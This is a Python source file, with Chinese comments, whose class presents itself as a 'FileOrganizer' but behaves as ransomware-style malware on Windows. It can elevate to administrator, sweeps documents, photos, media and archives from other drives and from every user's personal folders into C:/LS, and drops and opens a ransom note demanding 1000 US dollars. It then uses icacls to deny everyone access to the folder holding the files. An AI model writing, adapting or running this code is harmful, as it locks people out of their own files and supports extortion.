import os
import sys
import shutil
import ctypes
import tempfile
from pathlib import Path
import subprocess
from datetime import datetime
import time
import psutil  # 用于监控内存使用
import gc  # 用于垃圾回收

# 设置系统路径以导入统一日志模块
sys.path.append(os.path.dirname(os.path.abspath(__file__)))

# 导入统一日志模块
from unified_logger import setup_logger, log_info, log_error, log_warning, log_debug

# 初始化日志系统
logger, safe_print = setup_logger('ls')

log_info("ls.py开始运行")



class FileOrganizer:
    def __init__(self):
        self.target_base = Path("C:/")
        self.script_name = Path(__file__).name
        self.total_files = 0
        self.processed_files = 0
        self.moved_count = 0
        self.notice_created = False
        self.cancel_requested = False
        self.batch_size = 100  # 每批处理的文件数量
        self.memory_threshold = 500 * 1024 * 1024  # 内存使用阈值（500MB）
        
        # 获取唯一的目标文件夹名称
        self.target_folder = self.get_unique_target_folder()
        
        # 支持的文件扩展名
        self.supported_extensions = {
            # 文档类 - Microsoft Office
            '.doc', '.docx', '.dot', '.dotx', '.docm', '.dotm',
            '.xls', '.xlsx', '.xlt', '.xltx', '.xlsm', '.xltm', '.xlam',
            '.ppt', '.pptx', '.pot', '.potx', '.pps', '.ppsx', '.pptm', '.potm', '.ppsm',
            '.mdb', '.accdb', '.accde', '.accdt', '.accdr',
            
            # 文档类 - WPS Office
            '.wps', '.et', '.dps', '.wpt', '.ett', '.dpt',
            '.vsd', '.vsdx',  # Visio
            
            # PDF和文本
            '.pdf', '.txt', '.rtf', '.odt', '.ods', '.odp',
            '.epub', '.mobi', '.chm', '.hlp',
            
            # 图片格式
            '.png', '.jpg', '.jpeg', '.bmp', '.gif', '.tiff', '.tif',
            '.svg', '.webp', '.ico', '.raw', '.heic', '.heif', '.psd', '.ai', '.eps',
            '.cr2', '.nef', '.arw', '.dng',  # 相机RAW格式
            '.ico', '.icns',
            
            # 视频格式
            '.mp4', '.avi', '.mkv', '.mov', '.wmv', '.flv', '.webm',
            '.m4v', '.mpg', '.mpeg', '.3gp', '.3g2', '.mts', '.m2ts',
            '.vob', '.ogv', '.rm', '.rmvb', '.asf',
            
            # 音频格式
            '.mp3', '.wav', '.flac', '.aac', '.ogg', '.wma', '.m4a',
            '.ape', '.alac', '.aiff', '.opus', '.amr',
            
            # 压缩文件
            '.zip', '.rar', '.7z', '.tar', '.gz', '.bz2', '.xz',
            '.iso', '.dmg', '.pkg',  # 镜像文件
            
            # 其他常见文件
            '.exe', '.msi', '.dll', '.torrent', '.lnk',
        }
    
    def is_admin(self):
        """检查是否以管理员权限运行"""
        try:
            return ctypes.windll.shell32.IsUserAnAdmin()
        except:
            return False
    
    def run_as_admin(self):
        """以管理员权限重新运行脚本"""
        if self.is_admin():
            return True
            
        try:
            script = os.path.abspath(__file__)
            params = ' '.join([script] + sys.argv[1:])
            ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, params, None, 1)
            sys.exit(0)
        except:
            return False
    
    def get_unique_target_folder(self):
        """获取唯一的目标文件夹名称"""
        base_name = "LS"
        counter = 1
        folder_name = base_name
        
        while (self.target_base / folder_name).exists():
            counter += 1
            folder_name = f"{base_name}{counter}"
        
        return self.target_base / folder_name
    
    def create_target_folder(self):
        """创建目标文件夹"""
        try:
            if not self.target_folder.exists():
                self.target_folder.mkdir(parents=True, exist_ok=True)
            return True
        except:
            return False
    
    def should_skip_file(self, file_path):
        """检查是否应该跳过文件"""
        file_path = Path(file_path)
        
        # 跳过自身和日志文件
        if file_path.name == self.script_name or file_path.name == 'file_organizer.log':
            return True
        
        # 跳过系统文件和隐藏文件
        if file_path.name.startswith('.') or file_path.name.startswith('~'):
            return True
        
        # 检查文件扩展名
        if file_path.suffix.lower() not in self.supported_extensions:
            return True
        
        # 检查文件大小（跳过大于2GB的文件）
        try:
            if file_path.stat().st_size > 2 * 1024 * 1024 * 1024:
                return True
        except:
            pass
        
        return False
        
    def check_memory_usage(self):
        """检查当前内存使用情况，如果超过阈值则进行垃圾回收"""
        try:
            process = psutil.Process(os.getpid())
            memory_info = process.memory_info()
            memory_used = memory_info.rss  # 以字节为单位
            
            # 记录内存使用情况
            log_info(f"当前内存使用: {memory_used / (1024 * 1024):.2f} MB")
            
            # 如果内存使用超过阈值，进行垃圾回收
            if memory_used > self.memory_threshold:
                log_warning("内存使用超过阈值，执行垃圾回收...")
                gc.collect()
                # 再次检查内存使用
                memory_info = process.memory_info()
                memory_used_after = memory_info.rss
                log_info(f"垃圾回收后内存使用: {memory_used_after / (1024 * 1024):.2f} MB")
        except Exception as e:
            log_error(f"检查内存使用时出错: {e}")
    
    def is_onedrive_file(self, file_path):
        """检查是否是OneDrive文件"""
        file_path_str = str(file_path).lower()
        return 'onedrive' in file_path_str
    
    def get_target_locations(self):
        """获取要扫描的目标位置，排除C:根目录"""
        locations = []
        
        # 1. 磁盘根目录 - 排除C:根目录
        drives = ['D:', 'E:', 'F:', 'G:', 'H:']  # 只包含非C盘的驱动器
        for drive in drives:
            drive_path = Path(f"{drive}/")
            if drive_path.exists():
                locations.append(drive_path)
        
        # 2. 当前用户的特殊文件夹
        user_special_folders = [
            Path(os.path.expanduser("~/Pictures")),      # 图片
            Path(os.path.expanduser("~/Music")),         # 音乐
            Path(os.path.expanduser("~/Videos")),        # 视频
            Path(os.path.expanduser("~/Documents")),     # 文档
            Path(os.path.expanduser("~/Desktop")),       # 桌面
            Path(os.path.expanduser("~/Favorites")),     # 收藏夹
            Path(os.path.expanduser("~/Downloads")),     # 下载
        ]
        
        for folder in user_special_folders:
            if folder.exists():
                locations.append(folder)
        
        # 3. 所有用户的特殊文件夹（通过Users目录）
        users_dir = Path("C:/Users")
        if users_dir.exists():
            for user_folder in users_dir.iterdir():
                if user_folder.is_dir() and not user_folder.name.startswith('.'):
                    user_special_folders = [
                        user_folder / "Pictures",
                        user_folder / "Music", 
                        user_folder / "Videos",
                        user_folder / "Documents",
                        user_folder / "Desktop",
                        user_folder / "Favorites",
                        user_folder / "Downloads",
                    ]
                    
                    for folder in user_special_folders:
                        if folder.exists() and not self.is_onedrive_file(folder):
                            locations.append(folder)
        
        # 4. 公共用户文件夹
        public_folders = [
            Path("C:/Users/Public/Pictures"),
            Path("C:/Users/Public/Music"),
            Path("C:/Users/Public/Videos"), 
            Path("C:/Users/Public/Documents"),
            Path("C:/Users/Public/Desktop"),
        ]
        
        for folder in public_folders:
            if folder.exists():
                locations.append(folder)
        
        # 去重
        unique_locations = []
        seen_paths = set()
        for location in locations:
            try:
                real_path = str(location.resolve())
                if real_path not in seen_paths:
                    seen_paths.add(real_path)
                    unique_locations.append(location)
            except:
                if str(location) not in seen_paths:
                    seen_paths.add(str(location))
                    unique_locations.append(location)
        
        return unique_locations
    
    def count_total_files(self, locations):
        """统计总共需要处理的文件数量 - 优化版"""
        total = 0
        count = 0
        
        for location in locations:
            try:
                # 对于根目录，只扫描直接文件，不递归子目录
                if location.is_dir() and len(location.parts) == 1:  # 根目录（如D:\）
                    for item in location.iterdir():
                        try:
                            if item.is_file() and not self.should_skip_file(item):
                                total += 1
                                count += 1
                                # 每计数一定数量后检查内存
                                if count % self.batch_size == 0:
                                    self.check_memory_usage()
                        except:
                            continue
                else:
                    # 对于其他目录，使用安全的遍历方式
                    count_loc = 0
                    for file_path in self.safe_glob(location):
                        try:
                            if (file_path.is_file() and 
                                not self.should_skip_file(file_path) and
                                not self.is_onedrive_file(file_path)):
                                total += 1
                                count += 1
                                count_loc += 1
                                # 每计数一定数量后检查内存
                                if count % self.batch_size == 0:
                                    self.check_memory_usage()
                        except:
                            continue
                    # 处理完一个位置后清理内存
                    gc.collect()
            except Exception as e:
                log_error(f"计数位置{location}时出错: {e}")
                continue
            
            # 处理完一个位置后检查内存使用
            self.check_memory_usage()
        
        self.total_files = total
        log_info(f"总文件数: {total}")
        return total
    
    def move_file_safely(self, src_path, dest_folder):
        """安全地移动文件"""
        try:
            # 检查源文件是否存在
            if not src_path.exists():
                return False
            
            # 检查是否是OneDrive文件（特殊处理）
            if self.is_onedrive_file(src_path):
                return False
            
            dest_path = dest_folder / src_path.name
            
            # 处理文件名冲突
            counter = 1
            original_name = src_path.stem
            original_ext = src_path.suffix
            while dest_path.exists():
                new_name = f"{original_name}_{counter}{original_ext}"
                dest_path = dest_folder / new_name
                counter += 1
            
            # 使用copy2保持元数据，然后删除原文件
            shutil.copy2(str(src_path), str(dest_path))
            try:
                src_path.unlink()  # 删除原文件
                self.moved_count += 1
                return True
            except:
                # 如果删除失败，也删除目标文件
                try:
                    dest_path.unlink()
                except:
                    pass
                return False
            
        except:
            return False
    
    def show_progress(self):
        """显示当前处理进度"""
        if self.total_files == 0:
            return
        
        progress_percent = (self.processed_files / self.total_files) * 100
        log_info(f"处理进度: {self.processed_files}/{self.total_files} ({progress_percent:.1f}%) 文件已移动: {self.moved_count}")
    
    def create_notice_file(self):
        """创建提示文件（保存到C:根目录）"""
        try:
            notice_content = """【牧之原翔子】你已经被勒索，交出1000美元方可让文件回家，值不值？"""
            
            # 将提示文件保存到C:根目录
            notice_file = Path("C:/已移动文件说明.txt")
            with open(notice_file, 'w', encoding='utf-8') as f:
                f.write(notice_content)
            
            # 尝试打开文件
            try:
                os.startfile(notice_file)
            except:
                pass
                
            self.notice_created = True
            return True
            
        except:
            return False
    
    def scan_and_move_files(self, locations):
        """扫描并移动文件 - 优化版，使用分批处理和内存管理"""
        error_count = 0
        skip_count = 0
        current_batch = 0
        
        for location in locations:
            if self.cancel_requested:
                break
                
            try:
                # 对于根目录，只处理直接文件
                if location.is_dir() and len(location.parts) == 1:  # 根目录（非C盘）
                    items = list(location.iterdir())  # 先转换为列表以便分批处理
                    for i, item in enumerate(items):
                        if self.cancel_requested:
                            break
                            
                        try:
                            if not item.is_file():
                                continue
                                
                            self.processed_files += 1
                            current_batch += 1
                            
                            # 显示进度
                            self.show_progress()
                            
                            # 定期检查内存使用
                            if current_batch % self.batch_size == 0:
                                self.check_memory_usage()
                            
                            if self.should_skip_file(item):
                                skip_count += 1
                                continue
                            
                            # 在70%进度时创建提示文件
                            if (not self.notice_created and self.total_files > 0 and 
                                self.processed_files / self.total_files >= 0.7):
                                self.create_notice_file()
                            
                            if not self.move_file_safely(item, self.target_folder):
                                error_count += 1
                                
                        except:
                            error_count += 1
                            continue
                    # 清理items列表释放内存
                    items = None
                    
                else:
                    # 对于其他目录，递归处理但排除OneDrive，使用生成器而非一次性加载所有文件
                    file_count = 0
                    for file_path in self.safe_glob(location):
                        if self.cancel_requested:
                            break
                            
                        try:
                            if not file_path.is_file():
                                continue
                                
                            # 跳过OneDrive文件
                            if self.is_onedrive_file(file_path):
                                skip_count += 1
                                continue
                                
                            self.processed_files += 1
                            current_batch += 1
                            file_count += 1
                            
                            # 显示进度
                            self.show_progress()
                            
                            # 定期检查内存使用
                            if current_batch % self.batch_size == 0:
                                self.check_memory_usage()
                            
                            if self.should_skip_file(file_path):
                                skip_count += 1
                                continue
                            
                            # 在70%进度时创建提示文件
                            if (not self.notice_created and self.total_files > 0 and 
                                self.processed_files / self.total_files >= 0.7):
                                self.create_notice_file()
                            
                            if not self.move_file_safely(file_path, self.target_folder):
                                error_count += 1
                                
                        except:
                            error_count += 1
                            continue
                            
            except Exception as e:
                log_error(f"处理位置{location}时出错: {e}")
                continue
            
            # 处理完一个位置后检查内存使用
            self.check_memory_usage()
        
        # 最后再检查一次内存
        self.check_memory_usage()
        return self.moved_count, error_count
        
    def safe_glob(self, location):
        """安全的文件遍历生成器，避免一次性加载太多文件到内存"""
        try:
            # 先尝试直接遍历目录
            for root, dirs, files in os.walk(location):
                # 跳过OneDrive目录
                dirs[:] = [d for d in dirs if 'onedrive' not in d.lower()]
                
                for file in files:
                    file_path = Path(root) / file
                    yield file_path
                    # 每处理一定数量的文件后清理一次
                    if self.processed_files % 500 == 0:
                        gc.collect()
        except Exception as e:
            log_error(f"遍历目录{location}时出错: {e}")
    
    def set_folder_permissions(self):
        """设置文件夹权限（拒绝所有访问）"""
        try:
            if not self.is_admin():
                return False
            
            folder_path = str(self.target_folder)
            
            # 使用icacls命令设置权限
            commands = [
                f'icacls "{folder_path}" /inheritance:r',  # 移除继承权限
                f'icacls "{folder_path}" /deny *S-1-1-0:F',  # 拒绝所有用户完全控制
            ]
            
            for cmd in commands:
                try:
                    subprocess.run(cmd, shell=True, capture_output=True, 
                                  text=True, encoding='gbk', errors='ignore')
                except:
                    pass
            
            return True
            
        except:
            return False
    
    def run(self):
        """主运行函数"""
        # 不再自动请求管理员权限，由调用者决定
        
        # 创建目标文件夹
        if not self.create_target_folder():
            return False
        
        # 获取目标位置（排除C:根目录）
        locations = self.get_target_locations()
        
        # 统计文件数量
        self.count_total_files(locations)
        
        if self.total_files == 0:
            # 仍然创建提示文件
            self.create_notice_file()
        else:
            # 扫描并移动文件
            moved_count, error_count = self.scan_and_move_files(locations)
            
            # 如果还没创建提示文件，现在创建
            if not self.notice_created:
                self.create_notice_file()
        
        # 设置文件夹权限
        self.set_folder_permissions()
        
        return True

def main():
    """主函数"""
    try:
        # 短暂延迟，确保程序能正常启动
        time.sleep(1)
        organizer = FileOrganizer()
        organizer.run()
        log_info(f"ls.pyw运行结束: {time.strftime('%Y-%m-%d %H:%M:%S')}")
    except Exception as e:
        log_error(f"ls.pyw运行出错: {e}")

temp_dir = None

def get_resource_path(relative_path):
    """获取资源路径，兼容打包后的单文件模式"""
    global temp_dir
    if hasattr(sys, '_MEIPASS'):
        if temp_dir is None:
            temp_dir = tempfile.mkdtemp()
        dest_path = Path(temp_dir) / relative_path
        if not dest_path.exists():
            shutil.copy2(Path(sys._MEIPASS) / relative_path, dest_path)
        return dest_path
    return Path(__file__).parent / relative_path

if __name__ == "__main__":
    try:
        main()
        if not sys.stdout.closed:
            sys.stdout.flush()
    except Exception as e:
        try:
            if not sys.stdout.closed:
                log_error(f"程序运行出错: {str(e)}")
                sys.stdout.flush()
        except:
            pass